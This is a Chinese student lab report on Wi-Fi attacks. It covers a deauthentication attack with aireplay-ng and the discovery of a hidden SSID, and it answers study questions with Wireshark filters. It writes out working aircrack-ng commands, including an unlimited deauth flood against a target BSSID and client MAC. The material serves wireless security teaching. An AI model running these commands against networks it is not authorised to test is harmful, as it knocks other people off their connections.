# 第三章：无线接入网入侵与防御

---
## 实验目的
- Deauthentication 攻击
- 隐藏 SSID 发现

---
## 实验内容
### 实验一：基于 aireplay-ng 的 Deauthentication 攻击
#### 步骤一：进行攻击
首先使用手机连接到HUAWEI-Moblie，配置网卡进入监听模式后开启channel hoping模式抓包
```bash
sudo airmon-ng start wlan0
sudo airodump-ng wlan0mon
```
![](./img/进入监听模式.png)
![](./img/channelhoping模式抓包.png)

设置信道为11，与攻击目标一致
```bash
sudo airmon-ng start wlan0 11
```
![](./img/设置目标信道.png)

进行Deauthentication 攻击
```bash
aireplay-ng --deauth 0 -a [ROUTER_BSSID] -c [TARGET_MAC_ADDRESS] wlan0mon
```
![](./img/进行广播攻击.png)

#### 步骤二：捕获并分析攻击流量
打开两个终端，一个终端在指定信道上抓包，另一个终端进行Deauthentication攻击
![](./img/该终端进行攻击.png)
![](./img/该终端进行抓包.png)

#### 思考题一
1. 在分析数据包的过程中，如何快速过滤出所有的 Deauthentication 数据包？请给出对应的 Wireshark 过滤语法及截图。
```
wlan.fc.type_subtype == 0x000C 
```
![](./img/过滤所有数据包.png)

2. 请分析你捕获到的数据包，找出其中 ROUTER_BSSID 和TARGET_MAC_ADDRESS 均为你自己设备的数据包。请给出对应的Wireshark 过滤语法及截图。
```
wlan.bssid == 82:1C:6D:AA:EC:BF and wlan.da == [自己设备mac地址]
```
![](./img/筛选源及目标mac地址.png)

3. 请分析你捕获到的数据包，Deauthentication 数据包是何种 802.11 类型的帧，例如是管理帧、控制帧还是数据帧，通过报文中的哪个字段可以判断其类型？
属于802.11中的管理帧，在报文中的 Frame Control Field中的type字段中查看
![](./img/管理帧.png)

### 实验二：发现隐藏SSID
配置指定⽹卡 wlan0 进⼊监听模式后以channel hopping模式抓包，发现隐藏 SSID 的 BSSID 和信道。
![](./img/发现隐藏ssid.png)

指定信道进行抓包同时新建终端⽤ aireplay-ng 向指定 AP 发送 1 个解除认证⼴播包
```bash
sudo airodump-ng wlan0mon --channel 12 -w saved --beacons
sudo aireplay-ng --deauth 1 -a 62:81:48:B1:EC:BF wlan0mon -- ignore-negative-one
```
![](./img/发送解除认证广播包.png)
![](./img/找到隐藏的ssid.png)

#### 思考题二
1. 分析捕获到的数据包，查找目标隐藏 SSID 62:81:48:B1:EC:BF 发出的所有 Beacon 报文，并查看报文中 SSID 字段设置。请给出对应的Wireshark过滤语法及截图。
```
wlan.ta == 62:81:48:B1:EC:BF and wlan.fc.type_subtype == 0x0008
```
![](./img/过滤beacon报文.png)

2. 分析捕获到的数据包，查找哪些报文中包含了隐藏 SSID 62:81:48:B1:EC:BF 的 ESSID 名称？请给出任意一条报文的编号、报文的802.11 协议帧类型。请给出对应的 Wireshark 过滤语法及截图。
```
wlan.bssid == 62:81:48:B1:EC:BF and wlan.ssid == "HUAWEI-Mobile2"
```
![](./img/破解隐藏的ssid.png)
```
报文编号：12
帧类型：管理帧中的Probe Response
```